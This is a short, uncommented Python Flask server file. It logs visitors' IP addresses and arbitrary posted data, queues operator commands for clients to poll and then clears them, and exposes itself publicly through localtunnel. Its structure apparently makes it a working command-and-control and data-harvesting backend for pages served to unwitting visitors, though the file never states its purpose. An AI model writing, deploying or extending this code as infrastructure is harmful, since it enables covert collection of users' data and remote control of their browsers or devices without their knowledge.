import os
import json
import threading
import time
import subprocess
from flask import Flask, request, jsonify, send_from_directory

app = Flask(__name__)
BASE_DIR = os.path.dirname(os.path.abspath(__file__))
LOG = os.path.join(BASE_DIR, "reports.jsonl")
CMD = os.path.join(BASE_DIR, "commands.jsonl")
URL_FILE = os.path.join(BASE_DIR, "tunnel_url.txt")

def _read_jsonl(path):
    if not os.path.exists(path):
        return []
    with open(path, "r", encoding="utf-8") as f:
        return [json.loads(l) for l in f if l.strip()]

def _append_jsonl(path, obj):
    with open(path, "a", encoding="utf-8") as f:
        f.write(json.dumps(obj, ensure_ascii=False) + "\n")

@app.route("/")
def index():
    return send_from_directory(BASE_DIR, "index.html")

@app.route("/admin")
def admin():
    return send_from_directory(BASE_DIR, "admin.html")

@app.route("/collect", methods=["POST"])
def collect():
    data = request.get_json(force=True, silent=True) or {}
    _append_jsonl(LOG, {
        "ip": request.remote_addr,
        "at": time.strftime("%Y-%m-%d %H:%M:%S"),
        "body": data
    })
    return jsonify({"ok": True})

@app.route("/reports")
def reports():
    return jsonify(_read_jsonl(LOG))

@app.route("/cmd", methods=["POST"])
def cmd():
    data = request.get_json(force=True, silent=True) or {}
    data["ts"] = int(time.time())
    _append_jsonl(CMD, data)
    return jsonify({"ok": True})

@app.route("/getcmd")
def getcmd():
    cmds = _read_jsonl(CMD)
    open(CMD, "w").close()
    return jsonify(cmds)

def send_command(type_, value=None):
    obj = {"type": type_, "ts": int(time.time())}
    if value is not None:
        obj["value"] = value
    _append_jsonl(CMD, obj)

def get_reports():
    return _read_jsonl(LOG)

def _run_tunnel():
    try:
        p = subprocess.Popen(
            ["npx", "-y", "localtunnel", "--port", "8090"],
            stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True
        )
        for line in p.stdout:
            if "your url is:" in line:
                url = line.split("your url is:")[1].strip()
                with open(URL_FILE, "w") as f:
                    f.write(url)
                break
    except Exception as e:
        with open(URL_FILE, "w") as f:
            f.write("ERR: " + str(e))

def start_servers():
    threading.Thread(
        target=lambda: app.run(host="0.0.0.0", port=8090, debug=False, use_reloader=False),
        daemon=True
    ).start()
    threading.Thread(target=_run_tunnel, daemon=True).start()

def get_tunnel_url():
    if not os.path.exists(URL_FILE):
        return None
    with open(URL_FILE) as f:
        return f.read().strip()
